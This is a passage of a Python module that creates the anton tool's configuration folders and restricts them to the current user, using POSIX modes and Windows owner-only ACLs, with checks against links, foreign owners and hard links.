"""Folders and files that only the current user can open.

anton keeps keys, memory and conversation records in ``~/.anton`` and in each
project's ``.anton``. On macOS and Linux the process umask leaves a new folder
at 0755, so another local account can list it and read every file in it.
`make_private_dir` makes such a folder 0700, and the files inside are then
private because their folder is. It changes a folder only when the current
user owns it, and it never follows a symbolic link at the folder's name: the
link's target belongs to whoever made the link.

On Windows a new folder takes its parent's access list. Inside the user's
profile that list already shuts out other standard accounts, so a folder there,
such as ``~/.anton``, is only created. A repository outside the profile, such as
``C:\\src\\app``, lets every local account read it, so for a folder that can
sit anywhere, such as a project's ``.anton``, `make_private_dir` first checks
that the folder's owner is the user, Administrators or SYSTEM, and then gives
it an access list that grants only SYSTEM, Administrators and the user, with
inherited access removed. Project callers reapply the list before writing so a
copied or restored directory cannot retain broad inherited access.

A folder that already existed can hold entries another account put there while
it was open. `OwnEntryCheck` refuses those, and `cut_extra_names` gives a file
with a second name, which another account may hold, a single name again. It
checks the names anton reads at every visit, and every entry of the folder
once, after the folder is private (`check_private_tree_once`).
"""

from __future__ import annotations

import errno
import functools
import hashlib
import logging
import ntpath
import os
import re
import secrets
import shlex
import shutil
import stat
import subprocess
import sys
import tempfile
import threading
import time
import unicodedata
from collections import deque
from collections.abc import Callable, Iterable, Iterator
from contextlib import ExitStack, closing, contextmanager
from dataclasses import dataclass, field
from datetime import datetime, timezone
from enum import Enum
from pathlib import Path
from typing import Any, BinaryIO, NamedTuple

from pydantic import BaseModel, ConfigDict, Field, ValidationError, field_validator

from anton.utils.account_directory import Exposure, exposure, is_administrator, is_another_account
from anton.utils.nofollow import opened_dir_nofollow

_log = logging.getLogger(__name__)

_IS_WINDOWS = sys.platform == "win32"
_O_NOFOLLOW = getattr(os, "O_NOFOLLOW", 0)
# Opening a FIFO planted at the name returns at once instead of waiting.
_O_NONBLOCK = getattr(os, "O_NONBLOCK", 0)
_O_CLOEXEC = getattr(os, "O_CLOEXEC", 0)
_O_BINARY = getattr(os, "O_BINARY", 0)
_O_DIRECTORY = getattr(os, "O_DIRECTORY", 0)
# Opens a folder for looking names up in it, with no read access to it:
# Linux's O_PATH, macOS's O_SEARCH. A folder the user can search but not
# list, such as one at 0711, still opens.
_O_SEARCH_FOLDER = getattr(os, "O_PATH", 0) or getattr(os, "O_SEARCH", 0) or os.O_RDONLY

PRIVATE_DIR_MODE = 0o700
PRIVATE_FILE_MODE = 0o600

#: SYSTEM and Administrators, as SDDL writes them. With the current user's
#: SID, they are the only accounts the owner-only list grants anything: each
#: gets full control that every file and folder below inherits, and the list
#: replaces the folder's own list whole (`owner_only_sddl`). It holds no
#: OWNER RIGHTS entry, which means "whoever owns this" and which CPython's
#: os.mkdir(mode=0o700) gives a folder it creates on Windows since 3.12.4,
#: and no grant to another account, whoever added it. cowork's
#: ``ownerOnlySddl`` builds the same list for the folders it makes private,
#: and cowork-server's ``_owner_only_entries`` for a project's ``.anton``;
#: tests/test_workspace_private.py pins it.
_OWNER_ONLY_SDDL_GRANTEES = ("SY", "BA")

#: SYSTEM and BUILTIN\Administrators. Besides the user, these are the only
#: owners a private folder may have on Windows: an administrator can already
#: read any folder, so one an administrator owns exposes nothing more. cowork
#: and cowork-server accept the same owners.
_TRUSTED_OWNER_SIDS = frozenset({"S-1-5-18", "S-1-5-32-544"})

#: The marker `check_private_tree_once` leaves in ``~/.anton`` once it has
#: walked it. cowork's ``tightenLegacyHome`` reads and writes the same name,
#: with the same body (`_MarkerBody`), in ``~/.anton``.
HARD_LINKS_CUT_MARKER = ".hard-links-cut"
#: The marker `check_private_tree_once` leaves in a project's ``.anton`` once
#: it has walked it. cowork-server's ``private_project_folder`` reads and
#: writes the same name, with the same body, so a folder one walked is not
#: walked again by the other.
PRIVATE_TREE_MARKER = ".private-tree-checked"
#: A marker is a few dozen bytes; a larger file at its name is no marker.
#: cowork-server's ``_MARKER_MAX_BYTES`` is the same bound.
_MARKER_MAX_BYTES = 256

# A recursive change can cross a mount or affect every name of a hard link.
OWNERSHIP_ADVICE = "Ask an administrator to verify each entry and repair its ownership individually"


class _MarkerBody(BaseModel):
    """A marker's JSON body: the time its walk finished, as ISO 8601 text.

    cowork's ``writeMarker`` writes the same ``tightenedAt`` field, and
    cowork-server's ``PrivateTreeMarker`` reads and writes it, so a marker
    one of them left counts for the others. cowork's reader (``isMarkerBody``)
    takes only that one field, in UTC to the millisecond with a ``Z``, as
    JavaScript's ``toISOString`` writes it, so anton writes it that way too.
    """

    model_config = ConfigDict(extra="forbid")

    tightened_at: str = Field(
        alias="tightenedAt", pattern=r"^[0-9]{4}-[0-9]{2}-[0-9]{2}T[0-9]{2}:[0-9]{2}:[0-9]{2}\.[0-9]{3}Z$"
    )

    @field_validator("tightened_at")
    @classmethod
    def _valid_instant(cls, value: str) -> str:
        datetime.fromisoformat(value[:-1])
        return value


def _marker_names(marker: str) -> tuple[str, str]:
    """The names a marker may have, in order.

    Another account that could write the folder before it was private could
    plant a file at the first name to stop the walk for good, so the marker
    then goes to the second, and only the user's own marker counts at either.
    cowork's ``markerNames`` uses the same two.
    """
    return marker, f"{marker}.done"


class WalkMarker(NamedTuple):
    """The one-time walk's marker for a folder (`check_private_tree_once`), and how messages name the folder.

    ``folder`` names the folder as its caller reaches it, such as the user's
    ``~/.anton``, which may be a link. Messages name entries from
    ``shown_from``. ``name`` is the marker's first name (`_marker_names`).
    """

    folder: Path
    shown_from: Path
    name: str


def anton_dir_marker(*, base: Path, at_home: bool) -> WalkMarker:
    """The walk's marker for ``base/.anton``: `HARD_LINKS_CUT_MARKER` in ``~/.anton`` (``at_home``), `PRIVATE_TREE_MARKER` in a project's."""
    return WalkMarker(
        folder=base / ".anton", shown_from=base, name=HARD_LINKS_CUT_MARKER if at_home else PRIVATE_TREE_MARKER
    )


class PrivateFolderRefused(PermissionError):
    """anton won't use a folder, or an entry in one, and the message says why.

    The folder is a link, it or an entry belongs to another account, it
    couldn't take the owner-only list, or the one-time check of what it holds
    couldn't finish (`check_private_tree_once`). Any other OSError from the
    helpers here, such as EROFS or EMFILE, says nothing about whose folder it
    is.
    """


class CheckUnfinished(PrivateFolderRefused):
    """PrivateFolderRefused for a check that couldn't finish, such as on EIO, or for a file that changed while `OwnEntryCheck.read_file` read it (EAGAIN).

    It says nothing about who owns the entry, so a later try can pass, and
    the message says to try again (`_owner_check_unfinished`). ``reason``
    says what stopped it, such as "Input/output error".
    """

    reason: str = ""


def _owner_named(uid: int | None) -> str:
    """How a message names the account ``uid``: root, an administrator (`is_administrator`), who is not another account, or another account.

    ``uid`` is None on Windows, where the owner is a SID.
    """
    if uid == 0:
        return "root"
    if uid is not None and is_administrator(uid):
        return "an administrator"
    return "another account"


def _has_other_names(st: os.stat_result) -> bool:
    """Whether the entry whose lstat is ``st`` is no folder and has more than one name, so a change of its owner changes it at every name."""
    return not stat.S_ISDIR(st.st_mode) and st.st_nlink > 1


def _another_account(shown: object, *, uid: int | None = None, at_home: bool = False, other_names: bool = False) -> str:
    """Explain why the entry is refused. Changing a multi-name file would affect every name."""
    if other_names:
        owner = _owner_named(uid)
        where = ", with sudo if root owns the folder that holds it," if at_home else ","
        how = ", with sudo chown on ~/.anton or otherwise" if at_home else ""
        return (
            f"{shown} belongs to {owner} and has another name, which another account may have made, so anton won't "
            f"use it. Delete {shown}{where} then try again. Don't change its owner{how}: that would change it at "
            "every name"
        )
    if uid == 0 and at_home:
        return (
            f"{shown} belongs to root, as running anton with sudo can leave it, so anton won't use it. "
            f"{OWNERSHIP_ADVICE}, then try again"
        )
    owner = "root, as running anton with sudo can leave it," if uid == 0 else f"{_owner_named(uid)},"
    remove = "Remove it, with sudo if root owns the folder that holds it," if at_home else "Remove it,"
    return f"{shown} belongs to {owner} so anton won't use it. {remove} or make it yours, then try again"


def _is_home_anton(path: Path) -> bool:
    """Whether ``path`` is the user's ``~/.anton``, on macOS or Linux, as `_anton_dir_key` compares folders."""
    return not _IS_WINDOWS and _anton_dir_key(path) == _anton_dir_key(Path.home() / ".anton")


def _in_home_anton(path: Path) -> bool:
    """Whether ``path`` is the user's ``~/.anton`` or an entry in it, on macOS or Linux.

    It is compared by `_anton_dir_key` and by the real path of ``~/.anton``,
    which the user may have linked elsewhere, as `left_unread` compares an
    entry. A real path that is the home folder or holds it, as a link of
    ``~/.anton`` to ``/home`` or ``/`` gives, is no top: every entry of the
    home folder would sit in ``~/.anton`` by it, and a refusal there would
    give inappropriate recovery advice for unrelated files.
    """
    if _IS_WINDOWS:
        return False
    home = Path.home() / ".anton"
    key = _anton_dir_key(path)
    tops = {_anton_dir_key(home)}
    real = os.path.normcase(os.path.realpath(home))
    real_home = os.path.normcase(os.path.realpath(Path.home()))
    if not (real_home == real or real_home.startswith(real.rstrip(os.sep) + os.sep)):
        tops.add(real)
    return any(key == top or key.startswith(top + os.sep) for top in tops)


class _OwnedByAnotherAccount(PrivateFolderRefused):
    """PrivateFolderRefused for a folder another account owns.

    ``uid`` is that account's uid, or None on Windows, where the owner is a
    SID. ``at_home`` says the folder is ``~/.anton`` or one in it
    (`_another_account`). `make_private_dir` turns it into a message about
    the link when the folder is a followed link's target: that target, such
    as a system folder, is not the user's to remove or take.
    """

    def __init__(self, *, path: Path, shown: object, uid: int | None, at_home: bool = False) -> None:
        super().__init__(errno.EACCES, _another_account(shown, uid=uid, at_home=at_home), str(path))
        self.uid = uid


class _OwnerUnreadable(PrivateFolderRefused):
    """PrivateFolderRefused for an entry whose owner Windows won't tell anton.

    Windows denies reading the owner only to an account that is not the
    owner, such as for a folder another account locked down, and its bare
    "Access is denied" names neither the entry nor the case. `make_private_dir`
    turns it into a message about the link when the folder is a followed
    link's target.
    """

    def __init__(self, *, path: Path, shown: object) -> None:
        super().__init__(
            errno.EACCES,
            f"anton could not read who owns {shown}, so it may belong to another account, and anton won't use it. "
            "Remove it, or make it yours, then try again",
            str(path),
        )


class SecondNameKept(PrivateFolderRefused):
    """PrivateFolderRefused for a file anton could not give a single name (`cut_extra_names`).

    Another name of the file, which another account may hold, would see
    everything anton writes to it from then on. A read-only filesystem is not
    this case: no one can write the file there, so its EROFS is raised as it
    is. On Windows a file a running program has open or loaded, such as a
    scratchpad's ``.pyd`` in another anton session, can't be replaced, and
    Windows says only that access is denied, so the message names that case.
    """

    def __init__(self, *, path: Path, shown: object, cause: OSError) -> None:
        self.cause_errno = cause.errno
        reason = cause.strerror or str(cause)
        if _IS_WINDOWS and cause.errno == errno.EACCES:
            what_to_do = (
                "Another program, such as another anton session, may be using it: close that program, "
                "or remove the file, then try again"
            )
        else:
            what_to_do = "Make its folder writable, or remove the file, then try again"
        super().__init__(
            errno.EACCES,
            f"anton could not give {shown} a single name ({reason}), so another name of it may see what anton "
            f"writes there. {what_to_do}",
            str(path),
        )


#: The ``.anton`` folders this process refused, by `_anton_dir_key`.
_REFUSED_ANTON_DIRS: set[str] = set()

#: Whether `is_anton_dir` also takes a folder whose entry is the ``.anton``
#: beside it, which it looks up. Not on Linux, where names alone tell, as
#: the start's gate tells them (`anton.entry.start_folders`).
_ANTON_DIR_BY_ITS_ENTRY = not sys.platform.startswith("linux")


def is_anton_dir(folder: Path) -> bool:
    """Whether ``folder`` is a ``.anton``: by its name, as the platform compares names, or, off Linux, as another name of its parent's.

    Windows compares names without case, and a working folder typed as
    ``C:\\src\\proj\\.ANTON`` keeps that spelling in the process's working
    folder, so that folder is the project's ``.anton`` there. A working
    folder set by the 8.3 short name NTFS can give ``.anton``, such as
    ``C:\\src\\proj\\ANTON~1``, keeps that name too, which no comparison of
    names expands. Such a folder counts when its own entry, read without
    following a link, is the entry of ``.anton`` beside it, as
    cowork-server's ``_same_entry`` compares two names. A link to a
    ``.anton`` is its own entry, so it doesn't count. A volume that keeps no
    file numbers reports 0 for each, which would match any other, so it
    counts no such folder.

    On Linux the name alone decides (`_ANTON_DIR_BY_ITS_ENTRY`), and
    nothing is looked up. The CLI's start asks this of the working folder
    and of each folder above it, and the ``.anton`` beside one of those,
    such as ``/tmp/.anton`` beside ``/tmp/work``, is no folder the start's
    gate checks (`refuse_others_fuse_mounts_at_start`). Any account can make
    ``/tmp/.anton`` and mount its own FUSE filesystem there, and a lookup
    there would ask that account's program, which can hold the start by
    never answering.
    """
    if os.path.normcase(folder.name) == os.path.normcase(".anton"):
        return True
    if not _ANTON_DIR_BY_ITS_ENTRY:
        return False
    try:
        found = os.lstat(folder)
        named = os.lstat(folder.parent / ".anton")
    except (OSError, ValueError):
        return False
    return found.st_ino != 0 and os.path.samestat(found, named)


def _anton_dir_key(anton_dir: Path) -> str:
    """The folder's path with every component but its own name resolved.

    A home reached through a link, such as ``/home -> /export/home``, or a
    Windows 8.3 short name names ``~/.anton`` one way and the working folder's
    ``.anton`` another, and both find the same key. The name itself stays as
    it is, so a refused ``.anton`` that is a link doesn't refuse the folder it
    leads to: each spelling of that folder is checked on its own.
    """
    absolute = os.path.abspath(anton_dir)
    return os.path.normcase(os.path.join(os.path.realpath(os.path.dirname(absolute)), os.path.basename(absolute)))


def refuse_anton_dir(anton_dir: Path) -> None:
    """Record that this process refused ``anton_dir``.

    From then on `anton_dir_refused` names it, and `anton_home` and
    `host_anton_home` refuse it, so nothing reads or writes there.
    """
    _REFUSED_ANTON_DIRS.add(_anton_dir_key(anton_dir))


def anton_dir_refused(anton_dir: Path) -> bool:
    """Whether this process refused ``anton_dir`` (`refuse_anton_dir`).

    The folder is compared by its parent's real path plus its own name
    (`_anton_dir_key`), so a home reached through ``/home -> /export/home`` or
    an 8.3 short name matches. A ``.anton`` that is itself a link is checked,
    and refused, on its own.
    """
    return _anton_dir_key(anton_dir) in _REFUSED_ANTON_DIRS


def _require_not_refused(*, anton_dir: Path) -> None:
    if anton_dir_refused(anton_dir):
        raise PrivateFolderRefused(
            errno.EACCES, f"{anton_dir} was refused when anton started, so anton won't read or write it", str(anton_dir)
        )


def anton_home() -> Path:
    """``~/.anton``, created or made private to the current user.

    On Windows it is only created: it sits in the user's profile, and an
    owner-only list there would drop any grant an organization added to the
    profile. A ``~/.anton`` the start refused (`refuse_anton_dir`) raises
    PrivateFolderRefused, and so does one whose check here refuses it
    (`require_private_home`).
    """
    home = Path.home() / ".anton"
    _require_not_refused(anton_dir=home)
    require_private_home(home=home)
    return home


def require_private_home(*, home: Path) -> None:
    """`require_private_dir` for ``home``, the ``.anton`` folder in the user's home, which may be a link, then the CLI's checks of it.

    Every call checks the folder as the CLI's start does
    (`anton.workspace.check_anton_dir`). The check of the entries anton
    reads or writes there runs each time, so a link of the user's to
    another account's file, which only that check refuses, is refused at
    every call, not only at the one that closed the folder. The one-time
    walk then runs behind its marker (`check_private_tree_once`): the
    user's marker costs one read of it, and without one the folder is
    walked, so an entry that an earlier call's walk refused, which left no
    marker, is refused again instead of read. A ``~/.anton`` in the Windows
    profile is not walked (`keeps_profile_list`).

    When this call had to close the folder (`_Pinned.closed`), the walk runs
    whatever marker it holds: the folder was open until now, as a restore or
    a copy leaves it, so what it holds may be newer than the marker. Any
    host or writer that reaches a reopened ``~/.anton`` first therefore
    walks it, and the next start that finds it private takes only a marker
    such a walk left. On Windows a ``~/.anton`` linked outside the profile
    loses the old marker just before it gets the owner-only list
    (`require_private_dir`), so a refusal after the list leaves none either.
    Raises PrivateFolderRefused for a folder either check refuses.

    Each call first forgets the entries an earlier call recorded as root's
    that root or an administrator no longer owns, or that are gone
    (`_forget_root_leftovers_since_changed`), so a long-lived host whose
    user repaired ownership reads and saves them again from its next call, and
    walks the folder again once nothing unread is left in it.
    """
    if home.name != ".anton":
        raise PrivateFolderRefused(errno.EINVAL, "Expected an Anton home directory", str(home))
    _forget_root_leftovers_since_changed(home=home)
    # Imported here because anton.workspace imports this module.
    from anton.workspace import check_anton_dir

    with private_anton_dir(base=home.parent, at_home=True) as closed_this_run:
        check_anton_dir(base=home.parent, at_home=True, closed_this_run=closed_this_run)


#: Whether the host asked for private folders. The CLI does when it starts,
#: and so does a host that passes ``private_workspace=True`` to
#: `anton.core.runtime.build_chat_session`. The writers that only add a file
#: to ``~/.anton`` (a custom engine, the default data vault and the
#: installation id) follow it through `host_anton_home`.
_private_home_requested: bool | None = None
_policy_lock = threading.Lock()
_migration_lock = threading.RLock()


def set_private_home(*, enabled: bool) -> None:
    """Record whether the host wants ``~/.anton`` private to the user."""
    global _private_home_requested
    with _policy_lock:
        if _private_home_requested is not None and _private_home_requested != enabled:
            raise ValueError("All Anton sessions in this process must use the same private_workspace policy")
        _private_home_requested = enabled


def private_home_requested() -> bool:
    """The host's private workspace policy, fixed for this process once selected."""
    return _private_home_requested is True


def host_anton_home() -> Path:
    """``~/.anton`` as the host asked for it.

    Private, as `anton_home` makes it, when the host asked for that
    (`set_private_home`). Otherwise it is only created, so a managed host that
    leaves its workspace unprivate keeps the operator's modes on it.
    """
    if _private_home_requested:
        return anton_home()
    home = Path.home() / ".anton"
    _require_not_refused(anton_dir=home)
    home.mkdir(parents=True, exist_ok=True)
    return home


@contextmanager
def private_anton_dir(*, base: Path, at_home: bool) -> Iterator[bool]:
    """Hold the directory lock through validation, migration and marker publication."""
    marker = anton_dir_marker(base=base, at_home=at_home)
    with _migration_lock, ExitStack() as held:
        yield require_private_dir(
            path=marker.folder, windows_acl=not at_home, follow_link=at_home, marker=marker, held=held
        )


def _lock_migration(fd: int) -> None:
    """Coordinate with other Anton and cowork-server processes until the descriptor closes."""
    import fcntl

    try:
        fcntl.flock(fd, fcntl.LOCK_EX)
    except OSError as exc:
        # Some network filesystems cannot lock directories. The process lock
        # still serializes local sessions, and markers are invalidated first.
        if exc.errno not in (errno.ENOSYS, errno.ENOTSUP, errno.EOPNOTSUPP, errno.EINVAL):
            raise
        _log.warning("This filesystem cannot lock directories during migration")


def require_private_dir(
    *,
    path: Path,
    windows_acl: bool = False,
    follow_link: bool = False,
    marker: WalkMarker | None = None,
    held: ExitStack | None = None,
) -> bool:
    """Refuse private persistence when the folder cannot be protected.

    `make_private_dir` raises PrivateFolderRefused for a folder another
    account owns or one that couldn't take the owner-only list. Its False, a
    link at the name or a folder swapped while it worked, becomes a
    PrivateFolderRefused here that says so.

    Returns whether this call closed the folder (`_Pinned.closed`): it was
    open to other accounts until now, so what it holds may be newer than any
    marker in it (`check_private_tree_once`).

    Remove stale markers before restricting access. A failed removal must
    leave the old permissions visible so that every retry repeats the check.
    """
    pinned = _pin_private_dir(path=path, windows_acl=windows_acl, follow_link=follow_link, marker=marker, held=held)
    if not pinned.private:
        raise PrivateFolderRefused(
            errno.EACCES,
            f"{path} is a link, or changed while anton made it private. Remove the link to let anton make a private folder",
            str(path),
        )
    return pinned.closed


#: chmod errors that mean the filesystem keeps no modes, so the folder is used
#: as it is. Any other errno, such as EIO, ENOSPC, EROFS or EACCES, is an error.
_MODES_NOT_KEPT_ERRNOS = frozenset(
    code for code in (errno.EPERM, errno.ENOTSUP, errno.EOPNOTSUPP, getattr(errno, "ENOSYS", None)) if code
)


def make_private_dir(*, path: Path, windows_acl: bool = False, follow_link: bool = False) -> bool:
    """Create or tighten a directory and report whether it is private.

    A link is never changed unless ``follow_link`` is set. The user's own
    ``~/.anton`` sets it, since a dotfiles setup or a move to another disk
    links it; the folder the link resolves to is then tightened when this user
    owns it. A project's ``.anton`` never sets it: a repository can commit a
    link that points outside itself. Missing ancestors belong to the project
    and retain their normal creation modes. Windows profile directories keep
    their profile ACL. Elsewhere pass windows_acl=True to remove inherited
    grants before writing.

    Returns False only for a link at the name (ELOOP), something other than a
    folder swapped in (ENOTDIR), or a different folder found at the name.
    Raises PrivateFolderRefused for a folder another account owns, for one
    whose owner Windows won't tell, and for one that couldn't take the
    owner-only list; for a followed link's target another account, root or
    an administrator owns, or whose owner Windows won't tell, the message
    asks the user or an administrator to verify the link. It lets any
    other OSError, such as EMFILE, EIO or EROFS, through: those say nothing
    about whose folder it is.

    A filesystem that keeps no modes, such as WSL's ``/mnt/c``, exFAT or an
    SMB share, leaves the folder as it is, with a warning: no mode can protect
    it, and refusing would stop the user without stopping any reader. So does
    one that records no owner, such as a VirtualBox shared folder, where every
    entry reports the same foreign uid, or a Samba or NAS share that reports
    the server's own SIDs as every owner on Windows (`_keeps_no_owner`,
    `_windows_keeps_no_owner`). On a local Windows volume a folder another
    account owns is always refused.
    """
    return _pin_private_dir(path=path, windows_acl=windows_acl, follow_link=follow_link, marker=None).private


class _Pinned(NamedTuple):
    """What `_pin_private_dir` found and did."""

    #: Whether the folder is private, as `make_private_dir` reports it.
    private: bool
    #: Whether this call closed the folder: it changed its mode to 0700, or
    #: gave it the owner-only list. Other accounts could reach it until then.
    #: cowork's ``closedThisRun`` is the same fact.
    closed: bool


_NOT_PRIVATE = _Pinned(private=False, closed=False)
#: Private as `make_private_dir` reports it, with nothing changed: already
#: 0700 or owner-only, or on a filesystem that keeps no modes or no owner.
_UNCHANGED = _Pinned(private=True, closed=False)


def _pin_private_dir(
    *, path: Path, windows_acl: bool, follow_link: bool, marker: WalkMarker | None, held: ExitStack | None = None
) -> _Pinned:
    """`make_private_dir`, also reporting whether this call closed the folder.

    ``marker`` is `require_private_dir`'s.
    """
    if follow_link and _is_link_or_junction(path=path):
        target = Path(os.path.realpath(path))
        if not target.is_dir():
            return _NOT_PRIVATE
        # The profile's list protects a home inside the profile. A link to
        # another disk lands where that list doesn't reach, so the folder
        # there gets the owner-only list, as POSIX tightens it to 0700.
        outside_profile = _IS_WINDOWS and not _is_within(path=target, root=Path.home())
        try:
            if _IS_WINDOWS and not outside_profile and not windows_acl:
                # The list's owner check covers the other targets.
                _require_windows_owner(path=target, shown=path, st=os.lstat(target))
            return _pin_private_dir(
                path=target, windows_acl=windows_acl or outside_profile, follow_link=False, marker=marker, held=held
            )
        except _OwnedByAnotherAccount as exc:
            raise _link_to_a_folder_not_the_users(path=path, target=target, uid=exc.uid, filename=exc.filename) from exc
        except _OwnerUnreadable as exc:
            raise PrivateFolderRefused(
                errno.EACCES,
                f"{path} links to {target}, whose owner anton could not read. "
                "Remove the link to let anton make a private folder",
                exc.filename,
            ) from exc
    if _IS_WINDOWS and not windows_acl:
        path.mkdir(parents=True, exist_ok=True)
    else:
        try:
            _mkdir_unless_taken(path=path)
        except FileNotFoundError:
            path.parent.mkdir(parents=True, exist_ok=True)
            _mkdir_unless_taken(path=path)

    st = os.lstat(path)
    # Before Python 3.12 os.path.isjunction is absent, and lstat represents
    # a directory junction as a directory with a mount-point reparse tag.
    if stat.S_ISLNK(st.st_mode) or _is_name_surrogate(st):
        return _NOT_PRIVATE
    if not stat.S_ISDIR(st.st_mode):
        raise FileExistsError(errno.EEXIST, os.strerror(errno.EEXIST), str(path))
    if _IS_WINDOWS:
        return _protect_windows_dir(path=path, st=st, marker=marker) if windows_acl else _UNCHANGED
    if st.st_uid != os.getuid():
        if _keeps_no_owner(path=path, st=st):
            _warn_modes_not_kept(path=path, cause="owner_not_kept")
            return _UNCHANGED
        raise _OwnedByAnotherAccount(path=path, shown=path, uid=st.st_uid, at_home=_in_home_anton(path))
    if marker is None and stat.S_IMODE(st.st_mode) == PRIVATE_DIR_MODE:
        return _UNCHANGED
    try:
        with ExitStack() as local:
            fd = (held or local).enter_context(opened_dir_nofollow(path.parent, (path.name,), list_entries=True))
            assert fd is not None
            if marker is not None:
                _lock_migration(fd)
            # Another process may have completed the migration while we waited.
            opened = os.fstat(fd)
            if (
                opened.st_uid != os.getuid()
                or not os.path.samestat(opened, st)
                or (marker is not None and not os.path.samestat(opened, os.lstat(path)))
            ):
                return _NOT_PRIVATE
            if stat.S_IMODE(opened.st_mode) == PRIVATE_DIR_MODE:
                return _UNCHANGED
            if marker is not None:
                root = _TreeFolder(path=marker.folder, fd=fd, st=opened)
                _drop_markers(
                    folder=root,
                    names=_marker_names(marker.name),
                    shown_from=marker.shown_from,
                    owners=_Owners(folder=marker.folder, opened=root, before_chmod=True),
                )
            if not _set_owner_only_mode(fd=fd, path=path, mode=PRIVATE_DIR_MODE):
                return _UNCHANGED
            return _Pinned(private=True, closed=True)
    except OSError as exc:
        if exc.errno not in (errno.ELOOP, errno.ENOTDIR):
            raise
        _log.warning(
            "Could not make a folder private",
            extra={"event": "private_folder_chmod_failed", "reason": errno.errorcode.get(exc.errno, "unknown")},
        )
        return _NOT_PRIVATE


def _link_to_a_folder_not_the_users(
    *, path: Path, target: Path, uid: int | None, filename: str | None
) -> PrivateFolderRefused:
    """Explain how to replace a link safely, leaving the target's ownership alone."""
    owner = _owner_named(uid)
    try:
        maker = None if _IS_WINDOWS else os.lstat(path).st_uid
    except OSError:
        maker = None
    if (
        maker is not None
        and maker != os.getuid()
        and is_administrator(maker)
        and _in_home_anton(path.parent)
        and not _is_home_anton(path)
    ):
        made_by = _owner_named(maker)
        return PrivateFolderRefused(
            errno.EACCES,
            f"{path} is a link {made_by} made in ~/.anton to {target}, which belongs to {owner}, so anton can't "
            "save into it. Ask an administrator to verify and replace this link without changing the target",
            filename,
        )
    return PrivateFolderRefused(
        errno.EACCES,
        f"{path} links to {target}, which belongs to {owner}. Remove the link to let anton make a private folder",
        filename,
    )


def _set_owner_only_mode(*, fd: int, path: Path, mode: int) -> bool:
    """Give the entry open at ``fd`` the owner-only ``mode``, and say whether it took it.

    ``path`` names the folder the warning is about: the folder open at
    ``fd``, or the folder that holds the file open there
    (`give_private_file_mode`). False, after a warning once per folder,
    where the filesystem keeps no modes: the chmod failed with one of
    `_MODES_NOT_KEPT_ERRNOS`, or it succeeded and the entry reads another
    mode, so it closed nothing. Any other error is raised, naming ``path``,
    since a chmod by descriptor names nothing. cowork-server's
    ``_make_owner_only`` applies the same rule.
    """
    try:
        os.fchmod(fd, mode)
    except OSError as exc:
        if exc.errno not in _MODES_NOT_KEPT_ERRNOS:
            raise OSError(exc.errno, exc.strerror, str(path)) from exc
        _warn_modes_not_kept(path=path, cause=errno.errorcode.get(exc.errno, "unknown"))
        return False
    if stat.S_IMODE(os.fstat(fd).st_mode) != mode:
        _warn_modes_not_kept(path=path, cause="mode_not_kept")
        return False
    return True


def give_private_file_mode(*, fd: int, path: Path) -> None:
    """Give the file open at ``fd``, which ``path`` names, mode 0600, on macOS and Linux.

    A filesystem that keeps no modes, or records no owner, such as vfat
    mounted for another uid, which refuses every chmod with EPERM, leaves
    the file at its mode, after a warning once for its folder
    (`_set_owner_only_mode`): no mode protects anything there. Any other
    error, such as EIO, raises PrivateFolderRefused, naming the file.
    """
    try:
        _set_owner_only_mode(fd=fd, path=path.parent, mode=PRIVATE_FILE_MODE)
    except OSError as exc:
        raise PrivateFolderRefused(
            exc.errno or errno.EIO,
            f"anton could not make {path} readable only by you ({exc.strerror or exc}). Try again",
            str(path),
        ) from exc


#: The reparse tag of a Windows directory junction, as `mklink /J` makes.
_IO_REPARSE_TAG_MOUNT_POINT = 0xA0000003
#: The reparse-tag bit Windows sets on a tag that redirects a name to another
#: place: symbolic links and junctions have it, cloud-file placeholders, such
#: as OneDrive's, don't.
_REPARSE_TAG_NAME_SURROGATE = 0x20000000


def _is_name_surrogate(st: os.stat_result) -> bool:
    """Whether ``st`` is of a Windows link or junction, by its reparse tag."""
    return bool(getattr(st, "st_reparse_tag", 0) & _REPARSE_TAG_NAME_SURROGATE)


def _is_link_or_junction(*, path: Path) -> bool:
    """Whether ``path`` is a symbolic link or, on Windows, a directory junction.

    A folder moved to another disk is usually linked back with a junction, and
    os.path.islink is False for one. Before Python 3.12 os.path.isjunction is
    absent, so the mount-point reparse tag from lstat stands in for it.
    """
    if os.path.islink(path):
        return True
    isjunction = getattr(os.path, "isjunction", None)
    if isjunction is not None:
        return bool(isjunction(path))
    try:
        return getattr(os.lstat(path), "st_reparse_tag", 0) == _IO_REPARSE_TAG_MOUNT_POINT
    except OSError:
        return False


def _mkdir_unless_taken(*, path: Path) -> None:
    """``os.mkdir(path, 0o700)``, passing over a name something already holds.

    Some systems report EACCES or EROFS rather than EEXIST for a name that
    exists, as ``Path.mkdir`` notes, so any error counts as taken when
    something is at the name. FileNotFoundError for a missing parent raises.
    """
    try:
        os.mkdir(path, PRIVATE_DIR_MODE)
    except OSError as exc:
        try:
            os.lstat(path)
        except FileNotFoundError:
            raise exc from None


def _keeps_no_owner(*, path: Path, st: os.stat_result) -> bool:
    """Whether the filesystem holding the folder ``path`` records no owner.

    Some mounts, such as a VirtualBox shared folder or a CIFS share mounted
    without ``uid=``, report one foreign uid for every entry. The test is a
    file this process makes in the folder: if it reports another uid too, the
    filesystem records none. False when the file reports this uid, so the
    folder's owner is real, and False when the file can't be made.
    `_windows_keeps_no_owner` is the same test on Windows.
    """
    try:
        with opened_dir_nofollow(path.parent, (path.name,)) as dir_fd:
            if not os.path.samestat(os.fstat(dir_fd), st):
                return False
            return _keeps_no_owner_in(dir_fd=dir_fd)
    except OSError:
        return False


def _keeps_no_owner_in(*, dir_fd: int) -> bool:
    """`_keeps_no_owner` for the folder open at ``dir_fd``, whatever its path names now."""
    name = f".anton-owner-probe-{secrets.token_hex(8)}"
    flags = os.O_WRONLY | os.O_CREAT | os.O_EXCL | _O_NOFOLLOW | _O_CLOEXEC
    try:
        fd = os.open(name, flags, PRIVATE_FILE_MODE, dir_fd=dir_fd)
        try:
            return os.fstat(fd).st_uid != os.getuid()
        finally:
            os.close(fd)
            os.unlink(name, dir_fd=dir_fd)
    except OSError:
        return False


def write_bits_count_at(*, dir_fd: int, folder: Path, device: int | None = None) -> bool:
    """Whether a file's group and other write bits in the folder open at ``dir_fd`` say which accounts can write it, on macOS and Linux.

    ``folder`` names that folder in the warning. The test is a file this
    process makes in the folder and gives mode 0600
    (`_set_owner_only_mode`). They don't count on a filesystem that keeps
    no modes, such as exFAT, an SMB share or WSL's ``/mnt/c``, where every
    file reads 0777 whoever can write it: the file then reads another mode,
